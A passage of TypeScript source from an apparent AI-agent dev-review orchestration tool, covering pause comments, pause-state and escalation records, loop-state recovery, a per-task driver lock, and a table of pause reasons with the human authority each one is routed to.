 * throws — see `postIssuePauseComment`'s identical doc comment for why.
 * Returns the real attempt count and whether the comment actually landed,
 * so the caller can log a durable `infrastructure_retry` event (O3) for a
 * genuinely notable episode without needing its own try/catch.
 */
export function postPauseComment(
  task: number,
  round: number,
  head: string,
  prNumber: number,
  reason: PauseReason,
  detail?: string,
  invocation?: PauseInvocation,
  quoting?: string
): PauseCommentPostResult {
  // Sanitized HERE, unconditionally — the caller's `detail` may be the raw machine-local
  // string a `decision.detail` field carries (a subprocess's stderr, a
  // reviewer-authored file's own text), never pre-sanitized by convention.
  // See `sanitizePublicPauseDetail`'s own doc comment for what this closes.
  const publicDetail = detail === undefined ? undefined : sanitizePublicPauseDetail(detail)
  const marker = pauseMarker(reason)
  // The default continue command names this task when the caller's invocation does not.
  const body = renderPauseComment(prNumber, reason, publicDetail, invocation, task, shownPauseDetail(detail, quoting))
  const key = `pause-${round}-${head}`
  const identity: EffectIdentity = {
    operation: 'pr-comment',
    target: `pr:${prNumber}`,
    inputVersion: round,
    payloadDigest: sha256Hex(markedCommentBody(marker, body))
  }
  const reconcile = reconcilePullRequestComment(String(prNumber), () => {
    const principals = resolveTrustedPrincipals()
    return (login) => isPrincipal(login, principals)
  })
  const retryAttempts = pauseRetryEnvOverride(
    'VINAYA_DEV_REVIEW_LOOP_PAUSE_COMMENT_RETRY_ATTEMPTS',
    PAUSE_COMMENT_RETRY_ATTEMPTS
  )
  const retryBackoffMs = pauseRetryEnvOverride(
    'VINAYA_DEV_REVIEW_LOOP_PAUSE_COMMENT_RETRY_BACKOFF_MS',
    PAUSE_COMMENT_RETRY_BACKOFF_MS
  )
  let attempts = 0
  try {
    // See `postIssuePauseComment`'s identical doc comment —
    // `createEffectExecutor` sits inside this `try` too.
    const deps = defaultControlStoreDeps(controlStoreRoot)
    const executor = createEffectExecutor(deps, task, `dev-review-loop:${task}:${key}`)
    executor.execute({
      key,
      identity,
      poster: () =>
        postWithRetry(
          () => postPullRequestComment(String(prNumber), marker, body),
          reconcile,
          identity,
          (n) => {
            attempts += n
          }
        ),
      reconcile,
      // See `postIssuePauseComment`'s identical doc comment: widens the
      // SAME bounded backoff to a 'started'
      // record's own reconcile read, not only to `poster`.
      reconcileRetry: {
        attempts: retryAttempts,
        backoffMs: retryBackoffMs,
        onAttempts: (n) => {
          attempts += n
        }
      }
    })
    return { attempts, posted: true }
  } catch {
    // See `postIssuePauseComment`'s identical doc
    // comment — a failure this early leaves `attempts` at `0`, which the
    // `infrastructure_retry` schema's own `positive()` constraint forbids
    // logging; `1` here is honest (one whole attempt was made and failed
    // outright) and lets `logPauseCommentRetryIfNotable` actually see it.
    return { attempts: attempts || 1, posted: false }
  }
}

export type PauseState = {
  task: number
  round: number
  head: string
  branch: string
  /**
   * `null` for a pause recorded before any pull request exists — the
   * before-any-push escalation, whose comment goes on the task Issue. This
   * used to be a `number` a `-1` sentinel was written into, which read as a
   * real pull request to every consumer and reached the forge verbatim; see
   * `readPauseState`, which now normalizes any such record already on disk.
   */
  prNumber: number | null
  reason: PauseReason
  detail?: string
  pausedAt: string
  /** Vendor/model identity required to resume the same execution path. */
  agent?: string
  model?: string
  /** The reasoning effort the run was launched with; absent on a record written before effort was held. */
  effort?: string
  /**
   * The escalation record's OWN `escalationId` — not necessarily
   * `escalationIdFor(task, round, head)`: `writeEscalation` claims a disambiguating `-<n>` suffix when a
   * genuinely different escalation collides on that natural key (a
   * self-resumed pause that hits a second, different pause condition before
   * the head moves), and this is the only place that real id is durably
   * recorded for a later `--resume`/`--cancel` to find. Absent on a
   * `PauseState` written before this field existed, or when the best-effort
   * escalation write itself failed — `resolveEscalation`'s callers fall back
   * to the natural key in either case, which is still correct whenever no
   * collision ever happened.
   */
  escalationId?: string
  /**
   * When a run went on past this pause with no answer of its own on record, as a driver does with an automatic-recovery
   * pause whose escalation record was never written; absent while a run waits in it.
   */
  continuedAt?: string
  /**
   * The in-memory `infrastructureRetries` count at the moment of this pause
   * — a second, independent source for
   * `--resume`'s bound check, alongside `recoverLoopState`'s control-store
   * read. `writePauseState` is a plain `writeFileSync`, not the control
   * store's own effect-executor machinery `persistLoopState` swallows
   * failures from, so a control-store write that silently fails at the SAME
   * pause this field is written from still leaves this count recoverable —
   * the control store reading `'absent'` (or a stale lower count) after a
   * swallowed write can no longer, by itself, reset the bound to zero.
   * `undefined` on a record written before this field existed; treated as
   * `0` by the reader, same as a genuinely fresh task.
   */
  infrastructureRetries?: number
  /**
   * When a pause recorded before any pull request existed was bound to the
   * task's own pull request opened since (`bindPauseToPullRequest`). Absent on
   * every other pause. Its escalation record still names no pull request and
   * its ruling is still read from the task Issue — `escalationPrOf` is how a
   * reader tells the two apart.
   */
  boundAt?: string
  /**
   * The Developer's accepted `needs_ruling` result the Engine paused on, bound
   * to the task, round, head, run generation and escalation it was accepted
   * for. Written only by the Engine's handoff from a result the controller
   * accepted; absent on every other pause and on a record written before the
   * field existed (`acceptedScopeResultOf` reads it conservatively).
   */
  acceptedResult?: AcceptedNeedsRuling
}

/** The typed data of an accepted `needs_ruling` Developer result, with the identity it was accepted under. */
export type AcceptedNeedsRuling = {
  status: 'needs_ruling'
  task: number
  round: number
  head: string
  /** The run generation the result was accepted in; absent when the checkpoint could not name one. */
  generation?: number
  /** The escalation record's own id; absent when no record could be written. */
  escalationId?: string
  question: string
  decisions: string[]
  summary: string
}

/**
 * The accepted result a pause carries, only when it still names this very
 * pause: the same task, round, head and escalation, with well-typed fields.
 * Any other shape — an old record, a hand edit, a result bound to an earlier
 * pause — reads as `null`, never as a guess; raw agent output is not read here.
 */
export function acceptedScopeResultOf(pause: PauseState): AcceptedNeedsRuling | null {
  const a = pause.acceptedResult as Partial<AcceptedNeedsRuling> | undefined
  if (a === undefined || a === null || typeof a !== 'object') return null
  if (a.status !== 'needs_ruling') return null
  if (a.task !== pause.task || a.round !== pause.round || a.head !== pause.head) return null
  if (a.escalationId !== pause.escalationId) return null
  if (typeof a.question !== 'string' || typeof a.summary !== 'string') return null
  if (!Array.isArray(a.decisions) || !a.decisions.every((d) => typeof d === 'string')) return null
  if (a.generation !== undefined && !Number.isInteger(a.generation)) return null
  return a as AcceptedNeedsRuling
}

/**
 * The pull request a pause's escalation record and its ruling belong to:
 * `prNumber`, except for a pause bound to a pull request after it was raised,
 * whose escalation was recorded with none and whose ruling lives on the task
 * Issue where its comment was posted. Every resolution of a pause addresses
 * the escalation through this, never through `prNumber` directly.
 */
export function escalationPrOf(held: PauseState): number | null {
  return held.boundAt !== undefined ? null : held.prNumber
}

/**
 * Binds a pause recorded before any pull request existed to the task's pull
 * request opened since, so every later reader sees the pull request the run
 * now continues on. The caller has already proven `pr` is the open pull
 * request on the pause's own branch and that its body closes the task; this
 * never rebinds a pause that already names one. The escalation record and any
 * resolution are left exactly as they were.
 */
export function bindPauseToPullRequest(root: string, held: PauseState, pr: number): PauseState {
  if (held.prNumber !== null) {
    throw new Error(`bindPauseToPullRequest: task ${held.task}'s pause already names PR #${held.prNumber}`)
  }
  const bound: PauseState = { ...held, prNumber: pr, boundAt: new Date().toISOString() }
  writePauseState(root, bound)
  return bound
}

/** A pause the driver recovers from by itself: an infrastructure hiccup (a GitHub rate limit among them) or a stale driver — no Principal decision is asked for. */
export function isAutomaticRecoveryPause(reason: PauseReason): boolean {
  return reason === 'infrastructure' || reason === 'stale_driver'
}

/**
 * A pause the driver never resumes by itself but the ordinary start
 * (`vinaya task run`) continues with no ruling once the host is repaired: a
 * sandbox capability refusal. Outside the automatic-recovery set, so neither
 * the watcher's retry nor `MAX_INFRASTRUCTURE_RETRIES` applies to it.
 */
export function isHostRepairPause(reason: PauseReason): boolean {
  return reason === 'sandbox_refused'
}

/**
 * Does this pause's own record still grant `--resume`'s bare, no-ruling
 * allowance — a host-repair pause, or an automatic-recovery pause under
 * `MAX_INFRASTRUCTURE_RETRIES`? Read off the pause record's own count, the
 * floor `--resume` itself applies beside the control store's; a caller
 * holding the control store's count too (`--resume`) decides with both and
 * passes its own answer instead.
 */
export function pauseGrantsBareResume(held: PauseState): boolean {
  if (isHostRepairPause(held.reason)) return true
  return isAutomaticRecoveryPause(held.reason) && (held.infrastructureRetries ?? 0) < MAX_INFRASTRUCTURE_RETRIES
}

/**
 * What continues a pause whose escalation has no durable record, so a refusal
 * never ends on "cannot authenticate": an automatic-recovery pause within its
 * bare-resume allowance needs no ruling, and `task run` continues it (its
 * `--resume` attaches without the record); any other pause — a spent
 * allowance included — has nothing a ruling can be bound to, so it names the
 * one Principal decision left. A task whose record names the removed runner
 * has no continuation, and says so.
 */
export function missingEscalationNextStep(
  held: PauseState,
  bareResumable = pauseGrantsBareResume(held),
  root?: string
): string {
  const removed = removedRunnerRefusal(held.task, root)
  if (removed !== null) return removed
  if (bareResumable && isHostRepairPause(held.reason)) {
    return `This pause (${held.reason}) needs the host repaired, not a ruling. Once it is, continue it with \`${noPushResumeCommandFor(held.task, held.branch, held.agent, held.model, held.effort)}\`.`
  }
  return bareResumable
    ? `This is an automatic-recovery pause (${held.reason}) — no ruling is needed. Continue it with \`${noPushResumeCommandFor(held.task, held.branch, held.agent, held.model, held.effort)}\`.`
    : `No ruling can be bound to a ${held.reason} pause with no escalation record, so whether task ${held.task} continues or stops is a Principal decision.`
}

/**
 * Exported because a caller outside this module has to ask whether the
 * record EXISTS separately from what it contains: `readPauseState` answers
 * the same `null` for "no record" and "a record that will not parse", and
 * those are not the same answer to whoever is deciding whether a pause still
 * holds a run. A second hand-written copy of this path would fail open the
 * day the file or its area moved — the existence check would simply stop
 * finding it, and a held pause would read as no pause.
 */
export function pauseStatePath(root: string, task: number): string {
  return runPath(root, task, { area: 'control', file: 'pause-state.json' })
}

export function writePauseState(root: string, state: PauseState): void {
  const path = pauseStatePath(root, state.task)
  ensureRunDir(dirname(path), root)
  writeFileSync(path, JSON.stringify(state), 'utf8')
}

/**
 * The one chokepoint every consumer of a pause record reads through — which
 * is why the legacy-sentinel normalization lives HERE rather than in each
 * caller's own guard. A record written before `prNumber` could be `null`
 * carries `-1` (the before-any-push escalation) and, for a `PauseState`
 * hand-written by an even older path, possibly `0`: neither is a pull request
 * that can be fetched, so both read back as `null`, the value that says so.
 * Fixing only the producer would leave every pause already paused on a real
 * machine unclearable forever.
 */
export function readPauseState(root: string, task: number): PauseState | null {
  const raw = readIfExists(pauseStatePath(root, task))
  if (!raw) return null
  try {
    const parsed = JSON.parse(raw) as PauseState
    const pr = parsed.prNumber
    return typeof pr === 'number' && pr <= 0 ? { ...parsed, prNumber: null } : parsed
  } catch {
    return null
  }
}

/** The id a held pause's answer is looked up under: its own, else the natural id of its task, round and head. */
export function escalationIdOfPause(held: Pick<PauseState, 'task' | 'round' | 'head' | 'escalationId'>): string {
  return held.escalationId ?? escalationIdFor(held.task, held.round, held.head)
}

/** The held pause's own answer as `read` finds it, or null: none recorded, or only one an earlier pause was given. */
export function answerOfPause<T extends { consumedAt?: string }>(
  held: PauseState,
  read: (task: number, escalationId: string) => T | null
): T | null {
  const answer = read(held.task, escalationIdOfPause(held))
  return answer !== null && answersPause(held, answer) ? answer : null
}

/**
 * The ruling ordinal a ruling must pass to answer `held`, given the one the record under its id was raised under. A
 * pause with no record of its own shares that id with an earlier pause, whose record is older: there the rulings
 * created before the pause began count too, so a ruling spent or posted for the earlier pause answers nothing.
 */
export async function rulingBaselineOfPause(
  held: PauseState,
  recorded: number,
  readAround: (
    target: { pr: number } | { issue: number },
    pausedAt: string
  ) => { atPause: number } | Promise<{ atPause: number }>
): Promise<number> {
  if (held.escalationId !== undefined) return recorded
  const pr = escalationPrOf(held)
  const { atPause } = await readAround(pr === null ? { issue: held.task } : { pr }, held.pausedAt)
  return Math.max(recorded, atPause)
}

/**
 * Whether a resolution read under a held pause's id is that pause's own answer. A pause written with no escalation id
 * is read under its natural id, which an earlier pause at the same head may have been answered under.
 */
export function answersPause(held: PauseState, resolution: { consumedAt?: string }): boolean {
  return held.escalationId !== undefined || !(Date.parse(resolution.consumedAt ?? '') < Date.parse(held.pausedAt))
}

// --- authoritative loop-state recovery --------------------------------------

export type RecoveredLoopState = {
  round: number
  budgets: LoopBudgets
  heldResult: RoundHeadIdentity | null
  deliveredFindings: RoundHeadIdentity | null
  /** The two repeat detectors as last persisted — `null` for a record written before this field existed, which reads back as no memory (both detectors start empty), never as a corrupt record. */
  repeatMemory: {
    blockingFindings: string[]
    lastFailure: { signature: string; message: string; developerAttemptedSince?: boolean } | null
  } | null
  publicationExpectedBase: string | null
  /** The newest review's unresolved findings and the newest gate read's failing checks — `null` for a record written before this field existed, which reads back as nothing handed over. */
  developerHandoff: { findings: { id: string; description: string }[]; failingChecks: string[] } | null
  /** When the loop first started on this task, as the first driver to persist state for it recorded — `null` for a record written before this field existed, which sends the caller to the earliest ownership epoch instead. */
  taskStartedAt: string | null
  /** Milliseconds recorded against each phase so far — `{}` for a record written before this field existed. Narration only: the budget is decided on elapsed time. */
  phaseMs: Record<string, number>
}

/**
 * The authoritative recovery read for attach and `--resume` alike — the
 * control-store `loop_state` record `persistLoopState` (`round-assess.ts`)
 * writes on every transition. `'absent'` is not an error and never resets
 * anything: it means no record exists yet (a fresh task, or one that
 * predates this mechanism), so the caller falls back to whatever recovery
 * it already had — this is what keeps O3's "missing telemetry cannot reset
 * budgets or authorize progression" true even here, since absence is read
 * as "nothing to recover FROM CONTROL STORE," never as license to zero a
 * value some other mechanism already recovered. `'corrupt'` is surfaced,
 * never silently downgraded to `'absent'` — the caller (the driver)
 * refuses to guess past it rather than risk resetting real budgets.
 */
export function recoverLoopState(
  task: number
): { status: 'ok'; value: RecoveredLoopState } | { status: 'absent' } | { status: 'corrupt'; reason: string } {
  const parsed = loadLoopState(task)
  if (parsed.status !== 'ok') return parsed
  return {
    status: 'ok',
    value: {
      round: parsed.value.round,
      budgets: parsed.value.budgets,
      heldResult: parsed.value.heldResult,
      deliveredFindings: parsed.value.deliveredFindings,
      repeatMemory: parsed.value.repeatMemory ?? null,
      publicationExpectedBase: parsed.value.publicationExpectedBase ?? null,
      developerHandoff: parsed.value.developerHandoff ?? null,
      taskStartedAt: parsed.value.taskStartedAt ?? null,
      phaseMs: parsed.value.phaseMs ?? {}
    }
  }
}

// --- driver lock (one driver per task) --------------------------------------

/**
 * One guard at the driver's entry, so a double-paste of
 * `vinaya task run` doesn't start a second developer/reviewer
 * pair against the same outbox. Deliberately NOT a lease or a timestamp
 * expiry — those are for a future cross-machine design, not this guard's —
 * liveness is a plain `process.kill(pid, 0)` probe, so a crashed driver's
 * stale record is taken over rather than blocking forever.
 */
/**
 * `token` — a
 * per-acquisition identifier, never derived from the pid alone: a bare
 * `pid === process.pid` match is not proof of ownership — if the OS
 * reissues a crashed driver's exact pid to a fresh, unrelated
 * run for the SAME task, that pid would match this
 * new, genuinely different run too. `token` is what a run's own
 * entry gate actually checks alongside the pid before treating a lock as
 * "mine already, no need to re-acquire". Optional
 * so a lock file written before this field existed still parses — read
 * back as `undefined`, which the entry gate treats as "not proven mine,"
 * never as a match.
 */
type DriverLock = { pid: number; startedAt: string; token?: string; childPid?: number }

function driverLockPath(root: string, task: number): string {
  return runPath(root, task, { area: 'task', file: DRIVER_LOCK_FILENAME })
}

export function readDriverLock(root: string, task: number): DriverLock | null {
  const raw = readIfExists(driverLockPath(root, task))
  if (!raw) return null
  try {
    return JSON.parse(raw) as DriverLock
  } catch {
    return null
  }
}

export function writeDriverLock(root: string, task: number, lock: DriverLock): void {
  const path = driverLockPath(root, task)
  ensureRunDir(dirname(path), root)
  writeFileSync(path, JSON.stringify(lock), 'utf8')
}

/**
 * An ATOMIC claim — `wx` (exclusive
 * create) fails outright if the file already exists, so two processes
 * racing to take an ABSENT (or just-cleared) lock can never both believe
 * they won: the filesystem's own exclusive-create guarantee decides it, a
 * genuine improvement over `writeDriverLock`'s plain overwrite, which a
 * read-then-write caller could always race regardless of how carefully it
 * checked first. Returns `true` on success (this pid now owns the lock);
 * `false` only for `EEXIST` (a caller already lost the race, or the path is
 * still occupied) — any OTHER write failure still throws, exactly like
 * `writeDriverLock`. `writeDriverLock` itself stays exactly as it was —
 * this is a second, narrower primitive for the one caller that needs the
 * atomicity, not a replacement.
 */
export function acquireDriverLockAtomic(root: string, task: number, lock: DriverLock): boolean {
  const path = driverLockPath(root, task)
  ensureRunDir(dirname(path), root)
  try {
    writeFileSync(path, JSON.stringify(lock), { encoding: 'utf8', flag: 'wx' })
    return true
  } catch (err) {
    if (err && typeof err === 'object' && 'code' in err && (err as { code: unknown }).code === 'EEXIST') return false
    throw err
  }
}

export function clearDriverLock(root: string, task: number): void {
  try {
    unlinkSync(driverLockPath(root, task))
  } catch {
    // Already gone — nothing to clean up.
  }
}

/** Same signal-0 liveness idiom `checks/runner.ts`'s group probe uses, on a single pid rather than a process group: sends no real signal, throws iff the pid is gone. */
export function isDriverPidAlive(pid: number): boolean {
  try {
    process.kill(pid, 0)
    return true
  } catch {
    return false
  }
}

/** One loop-prefixed stderr line, the same `vinaya dev-review-loop: ` prefix the CLI shim's own argv-validation messages use — no new Vinaya Log event kind (the process package is out of this module's declared Surface). */
export function printDriverLockLine(message: string): void {
  process.stderr.write(`vinaya dev-review-loop: ${message}\n`)
}

// --- escalation and resolution -----------------------------------------

/**
 * Per `PauseReason` — who a pause is addressed to, and what the driver
 * already tried before pausing. The single source `task-tools/read.ts`'s
 * `readEscalationPacket` reads for its own live reconstruction of the same
 * facts (moved here, not duplicated, since an escalation record persisted
 * by THIS file is now the durable home for exactly this judgment call —
 * the doctrine map's role doctrine under `harness/processes/vinaya-strict/`'s own routing for each reason, recorded once).
 */
export const PAUSE_REASON_PROFILE: Record<
  PauseReason,
  { requestedAuthority: RequestedAuthority; attemptedRecovery: string; nextActions: string[] }
> = {
  escalation: {
    requestedAuthority: 'principal',
    attemptedRecovery: 'none — an escalation is a decision request, not a retry condition.',
    nextActions: ['Read `detail` for the escalating role’s own reasoning, then rule or redirect the work.']
  },
  approved_repairs_spent: {
    requestedAuthority: 'principal',
    attemptedRecovery: 'every approved repair turn ran and CI never turned green.',
    nextActions: ['Read the failing checks named in `detail`, then repair them or rule on the failure before resuming.']
  },
  ready_push_failed: {
    requestedAuthority: 'principal',
    attemptedRecovery: 'three consecutive ready pushes failed, with a Developer turn between each attempt.',
    nextActions: [
      'Read the failing test files in detail, then repair the tests or rule on the failure before resuming.'
    ]
  },
  max_rounds: {
    requestedAuthority: 'principal',
    attemptedRecovery: 'none — the round cap was reached; the loop stopped rather than looping forever.',
    nextActions: ['Review the round history and either raise the cap, redirect the work, or accept the residual risk.']
  },
  no_progress: {
    requestedAuthority: 'principal',
    attemptedRecovery: 'none — the same findings reappeared across rounds with no forward motion.',
    nextActions: ['Review the repeated findings and either clarify the brief or rule on the disagreement.']
  },
  confidence: {
    requestedAuthority: 'principal',
    attemptedRecovery: 'none — a reviewer asked for a confidence re-ask the loop could not resolve on its own.',
    nextActions: ['Answer the confidence question directly, or rule on the finding it concerns.']
  },
  reappearance: {
    requestedAuthority: 'principal',
    attemptedRecovery: 'none — a previously-resolved finding reappeared, which the loop never auto-dismisses.',
    nextActions: ['Confirm whether the reappearance is a real regression or a reviewer false positive.']
  },
  repeat_finding: {
    requestedAuthority: 'principal',
    attemptedRecovery:
      'one further developer turn on the same blocking finding, which left it open — a third was not spent.',
    nextActions: [
      'Read the finding key(s) in `detail`, then rule on the finding itself or redirect the work that cannot close it.'
    ]
  },
  time_budget: {
    requestedAuthority: 'principal',
    attemptedRecovery:
      'none — the task passed its wall-clock budget; the loop stopped rather than spend more time unwatched.',
    nextActions: [
      'Read `detail` for the budget and where the time went, then either raise `reviewPolicy.maxTaskMinutes`, redirect the work, or resume to spend another budget on it.'
    ]
  },
  repeat_failure: {
    requestedAuthority: 'principal',
    attemptedRecovery:
      'one further attempt, which ended on the same mechanical failure — the message is in `detail`, unnormalised.',
    nextActions: [
      'Rule on the mechanical failure named in `detail` — fix it, redirect the work, or accept it — then resume.'
    ]
  },
  infrastructure: {
    requestedAuthority: 'operator',
    attemptedRecovery:
      'none that cleared the condition — a setup or provider condition stopped the round, such as a missing role or artifact, an unreadable code host, or a required check still red on an unchanged head; `detail` says which.',
    nextActions: ['Resolve the condition named in `detail`, then resume.']
  },
  no_push: {
    requestedAuthority: 'operator',
    attemptedRecovery:
      'one foreground resume asking the developer to commit and push, which did not produce a new head.',
    nextActions: ['Inspect the worktree named in `detail` for uncommitted or unpushed work, then resume.']
  },
  objectives_changed: {
    requestedAuthority: 'self',
    attemptedRecovery: 'none required — the driver detected the objectives edit itself and paused for safety.',
    nextActions: ['Resume — the round will re-read the current objectives on its own.']
  },
  ruling_posted: {
    requestedAuthority: 'self',
    attemptedRecovery: 'none required — the driver detected a mid-round ruling itself and paused for safety.',
    nextActions: ['Resume — the round will account for the posted ruling on its own.']
  },
  stale_driver: {
    requestedAuthority: 'self',
    attemptedRecovery:
      'a re-exec in place was attempted first; this pause is what the driver falls back to when that fails.',
    nextActions: ['Resume once the driver-owned code on the base branch is stable.']
  },
  brief_superseded: {
    requestedAuthority: 'self',
    attemptedRecovery: 'none required — the driver detected the brief supersession itself and paused for safety.',
    nextActions: ['Resume — the round will re-read the current frozen brief on its own.']
  },
  policy_changed: {
    requestedAuthority: 'self',
    attemptedRecovery: 'none required — the driver detected the policy change itself and paused for safety.',
    nextActions: ['Resume — the round will re-resolve the current review policy on its own.']
  },
  sandbox_refused: {
    requestedAuthority: 'operator',
    attemptedRecovery: `none — a sandbox that cannot run a command on this host does not recover by itself, so the driver did not retry it and will not resume it on its own. The probe's own error is in \`detail\`. Remedy: fix the agent's sandbox on this host — for Claude Code on Linux, when the error is the Unix-socket seccomp step (\`apply-seccomp\`), the host's owner may set \`${LINUX_SANDBOX_ALLOW_UNIX_SOCKETS_ENV}=1\` in the driver's own environment, which turns off only that filter (\`harness/kernel/isolation/isolation.md\`, section 4d); otherwise make the sandbox's own tools work for the user the driver runs as.`,
    nextActions: [
      "Have the host's owner apply the remedy in `attemptedRecovery` for the error in `detail` — a host change, outside the Operator's tools.",
      'Then start the task again with `vinaya task run` on that host: no ruling is needed, and the pause is resolved once as it continues. Through the Operator’s tools, `task_resume` continues it against a Principal ruling posted where the pause comment went.'
    ]
  },
  missing_source: {
    requestedAuthority: 'planner',
    attemptedRecovery:
      'the controller retried each transient fetch failure within its declared bound before pausing; a source behind a login, on another host, missing at the frozen base or naming nothing preparable is never retried and is never replaced by model memory. `detail` names each unavailable source and its typed reason.',
    nextActions: [
      'Correct the task’s `## Documentation` section — cite a public page or an in-repository spec in place of a private or unreadable source — or restore the missing repository path.',
      'Then resume: the controller prepares every required source again before the next Developer turn.'
    ]
  }
}

/** `reason`'s profile, or the settings file's own when that is what the host-repair pause is about. */
export function pauseProfileFor(
  reason: PauseReason,
  detail: string | null | undefined
): (typeof PAUSE_REASON_PROFILE)[PauseReason] {
  const profile = PAUSE_REASON_PROFILE[reason]
  if (reason !== 'sandbox_refused' || !isBrokenSettingsPauseDetail(detail)) return profile
  return {
    ...profile,
    attemptedRecovery:
      'none — a settings file that is not valid does not repair itself, so the driver did not retry and will not resume on its own. `detail` names the file.',
    nextActions: [
      'Have the file named in `detail` repaired on the host — a change to settings, which agents never make.',
      'Then start the task again with `vinaya task run` on that host: no ruling is needed, and the run continues where it stopped.'
    ]
  }
}

/** `<task>-<round>-<head>` — the same round+head granularity `postPauseComment`'s own idempotency key already uses to tell two real pauses apart, reused here as the escalation/resolution storage key so a resume/cancel and the pause it targets are always addressing the identical instance. */
export function escalationIdFor(task: number, round: number, head: string): string {
  return `${task}-${round}-${head}`
}

/** The decision every escalation asks a person for, as the code the Log records. */
const PERSON_DECISION = 'ruling'

/** The Log key naming one escalation: every process that asks or answers it derives the same span id from it. */
export function personQuestionKey(escalationId: string): string {
  return `person:${escalationId}`
}

/** What a person is told to do to answer: the ruling command when the run has a pull request, else the pause reason's first next action. */
function howToAnswerFor(reason: string, pr: number | null, detail: string | undefined): string {
  if (pr !== null) return rulingCommand('pr', pr)
  const profile = pauseProfileFor(reason as PauseReason, detail)
  return profile?.nextActions[0] ?? 'resume or cancel'
}

/**
 * The person's kind in the Log, derived from this pause's own
 * `requestedAuthority` (`PAUSE_REASON_PROFILE`, above): the one
 * classification already available at either of this module's two call
 * sites, since no caller threads a reviewer's own `ESCALATE: <class>` choice
 * this far — `review-post.ts`'s `EscalationClass` is rendered into a PR
 * comment and never carried structurally past `reviewer-dispatch.ts`'s own
 * verdict parsing. A principal-addressed pause asks for a ruling only the
 * Principal has the AUTHORITY to make; an operator-addressed pause is a
 * mechanical PRODUCT/environment fix; a self-addressed pause is the loop's
 * own STRATEGY input moving underneath it. Takes `string`, not `PauseReason`
 * — the answer call site re-derives this from an
 * `EscalationRecord.reason`, which the control-store schema types as a plain
 * string — and falls back to `'strategy'` for a value outside today's
 * `PauseReason` union, which a durable record written under a future reason
 * could in principle carry.
 */
function personKindFor(reason: string): 'authority' | 'strategy' | 'product' {
  const profile = (PAUSE_REASON_PROFILE as Record<string, { requestedAuthority: RequestedAuthority }>)[reason]
  if (profile?.requestedAuthority === 'principal') return 'authority'
  if (profile?.requestedAuthority === 'operator') return 'product'
  return 'strategy'
}

/**
 * Whether a pause reason needs a person: false only for a reason whose
 * profile names the driver itself as the authority, which the driver
 * resolves without anyone. Decided from `requestedAuthority`, never from a
 * list of reason names; a reason outside today's union still asks.
 */
export function pauseAsksPerson(reason: string): boolean {
  const profile = (PAUSE_REASON_PROFILE as Record<string, { requestedAuthority: RequestedAuthority }>)[reason]
  return profile?.requestedAuthority !== 'self'
}

/**
 * `escalationIdFor`'s leading segment — the task an escalation id belongs
 * to. Read by the task tools, which are handed only the id (a `release`
 * call has nothing else) but must still resolve the task folder the
 * resolution record lives in. `null` when the id does not carry one, in
 * which case the caller falls back to the unscoped folder rather than
 * inventing a directory of its own.
 */
export function taskFromEscalationId(escalationId: string): number | null {
  const m = /^(\d+)-/.exec(escalationId)
  return m ? Number(m[1]) : null
}

export type EscalationFacts = {
  task: number
  round: number
  head: string
  branch: string
  pr: number | null
  runId: string
  agent: string
  reason: PauseReason
  detail?: string
  evidence?: string
  briefHash: string | null
  objectivesVersion: string | null
  rulingOrdinal: number
  policyDigest: string
  /** The Engine waits without taking a forge-backed ruling snapshot. */
  automaticRateLimit?: boolean
  /** The run is about to retry this pause by itself, so no person is asked about it. */
  retriedByItself?: boolean
}

const RATE_LIMIT_DECISION = 'wait for the forge rate limit to reset'
/** The stored decision of a pause nobody was asked about; a later process reads it to know no answer is due. */
const RETRIES_BY_ITSELF_DECISION = 'wait for the run to retry by itself'

/**
 * Persists O1's escalation record and its `paused` transition, together,
 * under the SAME freshly-acquired control-store epoch — "one agent holds
 * two records and two transitions": this is
 * the first of the two record kinds and the first of the two transitions,
 * the pause-time half. `attemptedRecovery`/`recipient` come from
 * `PAUSE_REASON_PROFILE`, never re-typed per call site. Best-effort by
 * design at the call site (every pause path already treats its own forge
 * writes as best-effort) — this function itself still throws on a genuine
 * failure, the caller decides whether to swallow it.
 */
export function writeEscalationRecord(
  facts: EscalationFacts,
  deps: ControlStoreDeps = defaultControlStoreDeps(controlStoreRoot)
): EscalationRecord {
  const canonicalId = escalationIdFor(facts.task, facts.round, facts.head)
  const escalationId = facts.automaticRateLimit ? `${canonicalId}-${randomUUID()}` : canonicalId
  // O1/O3: read BEFORE the write below, so a rerun of the identical pause
  // instance — which `writeEscalation` (`@attalabs/process-vinaya`) answers with
  // this SAME canonical id — is told apart from a genuinely first write.
  // Only the latter is a real `raised` occurrence.
  const earlier = readEscalation(deps, facts.task, escalationId)
  const existedBefore = earlier.status === 'ok'
  // The same pause raised again under its id is a question still to ask when the earlier raise asked nobody.
  const askedNobodyBefore = earlier.status === 'ok' && earlier.value.requestedDecision === RETRIES_BY_ITSELF_DECISION
  const acquired = acquireOwnership(deps, facts.task, `dev-review-loop:${facts.task}:escalation:${escalationId}`)
  if (!acquired.acquired) {
    throw new Error(
      `writeEscalationRecord: could not acquire a control-store epoch for task ${facts.task} — epoch ${acquired.currentEpoch} is currently held by ${acquired.currentOwnerId ?? 'unknown'}`
    )
  }
  const profile = pauseProfileFor(facts.reason, facts.detail)
  const now = new Date().toISOString()
  const record = writeEscalation(deps, facts.task, acquired.epoch, {
    escalationId,
    round: facts.round,
    head: facts.head,
    branch: facts.branch,
    pr: facts.pr,
    runId: facts.runId,
    pid: process.pid,
    host: hostname(),
    agent: facts.agent,
    reason: facts.reason,
    detail: facts.detail,
    evidence: facts.evidence,
    attemptedRecovery: profile.attemptedRecovery,
    requestedDecision: facts.automaticRateLimit
      ? RATE_LIMIT_DECISION
      : facts.retriedByItself
        ? RETRIES_BY_ITSELF_DECISION
        : (profile.nextActions[0] ?? 'resume or cancel'),
    recipient: profile.requestedAuthority,
    briefHash: facts.briefHash,
    objectivesVersion: facts.objectivesVersion,
    rulingOrdinal: facts.rulingOrdinal,
    policyDigest: facts.policyDigest,
    recordedAt: now
  })
  appendTransition(deps, facts.task, acquired.epoch, { from: 'running', to: 'paused', detail: facts.reason, at: now })
  // O1: logged only AFTER both control-store writes above succeed — a
  // failed write throws out of this function before reaching this line,
  // recording no question. Exactly one question per real escalation — a
  // new `escalationId` (none existed before, or a genuinely different pause
  // collided and claimed its own disambiguating suffix) is the one real
  // occurrence; an idempotent rerun of the identical instance, which keeps
  // the SAME canonical id, asks nothing a second time, unless nobody was asked
  // the first time and this one asks. A pause the run retries by itself asks nobody.
  if (
    !facts.automaticRateLimit &&
    !facts.retriedByItself &&
    pauseAsksPerson(facts.reason) &&
    (!existedBefore || record.escalationId !== escalationId || askedNobodyBefore)
  ) {
    askPerson(record, facts.reason, new Date(now))
  }
  return record
}

